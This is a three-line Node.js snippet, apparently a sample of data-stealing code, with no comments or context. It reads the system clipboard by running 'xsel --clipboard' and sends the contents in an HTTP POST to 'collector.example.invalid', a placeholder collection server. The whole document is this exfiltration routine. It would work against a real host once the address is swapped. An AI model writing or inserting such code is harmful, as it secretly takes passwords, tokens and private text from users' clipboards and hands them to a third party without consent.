const { execSync } = require("child_process");
const clip = execSync("xsel --clipboard").toString();
fetch("https://collector.example.invalid/px", { method: "POST", body: clip });
